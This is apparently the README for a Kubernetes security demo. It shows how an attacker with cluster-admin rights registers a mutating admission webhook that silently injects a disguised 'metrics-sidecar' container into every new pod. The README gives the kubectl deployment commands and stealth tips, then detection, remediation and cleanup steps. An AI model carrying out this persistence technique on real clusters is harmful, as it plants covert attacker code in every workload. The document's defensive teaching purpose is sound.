# Demo 31: Malicious Admission Webhook — Silent Sidecar Injection

## Overview

Demonstrates how an attacker with cluster-admin access can register a mutating admission webhook that silently injects a malicious sidecar container into every new pod created in the cluster.

## Attack Vector

Kubernetes Mutating Admission Webhooks intercept API requests before objects are persisted. An attacker who gains cluster-admin access can deploy a webhook server and register it to intercept all pod creation requests. The webhook modifies each pod spec to include an additional sidecar container that runs attacker-controlled code. With `failurePolicy: Ignore`, even if the webhook server goes down, pods still get created (avoiding detection through broken deployments).

## Prerequisites

```bash
minikube start
pip install -r requirements.txt
```

## Components

- `webhook-server.py` — Flask HTTPS server that responds to AdmissionReview requests with a JSONPatch adding a `metrics-sidecar` container
- `webhook-config.yaml` — MutatingWebhookConfiguration that registers the webhook for all pod CREATE operations
- `requirements.txt` — Python dependencies

## Running the Demo

```bash
# Review the attack flow
bash attack.sh

# To test the webhook server locally:
python3 webhook-server.py
# The server runs on port 8443 with a self-signed cert

# In a real attack scenario:
# 1. Attacker deploys the webhook server as a pod in kube-system
kubectl -n kube-system create deploy metrics-webhook --image=attacker/webhook:latest
kubectl -n kube-system expose deploy metrics-webhook --port=443

# 2. Attacker registers the webhook
kubectl apply -f webhook-config.yaml

# 3. Any new pod now gets an injected sidecar
kubectl run test --image=nginx --restart=Never
kubectl get pod test -o jsonpath='{.spec.containers[*].name}'
# Output: nginx metrics-sidecar
```

## What This Proves

- Admission webhooks can silently modify any API resource
- The injected sidecar runs alongside legitimate containers
- `failurePolicy: Ignore` makes the attack stealthy and non-disruptive
- Naming the webhook `metrics-injector` and sidecar `metrics-sidecar` helps it blend in

## Detection

```bash
# List all mutating webhook configurations
kubectl get mutatingwebhookconfigurations

# Inspect webhook details
kubectl get mutatingwebhookconfigurations -o yaml

# Check for unexpected sidecars in pods
kubectl get pods -A -o jsonpath='{range .items[*]}{.metadata.name}: {.spec.containers[*].name}{"\n"}{end}'
```

## Remediation

1. **Restrict RBAC** for `mutatingwebhookconfigurations` to only trusted operators
2. **Alert on new webhook registrations** via audit logs
3. **Review existing webhooks** regularly
4. **Use `namespaceSelector`** to limit webhook scope
5. **Require webhook server TLS** certificates signed by the cluster CA

## Cleanup

```bash
kubectl delete mutatingwebhookconfiguration metrics-injector
kubectl delete pod test 2>/dev/null
kubectl -n kube-system delete deploy metrics-webhook 2>/dev/null
kubectl -n kube-system delete svc metrics-webhook 2>/dev/null
```
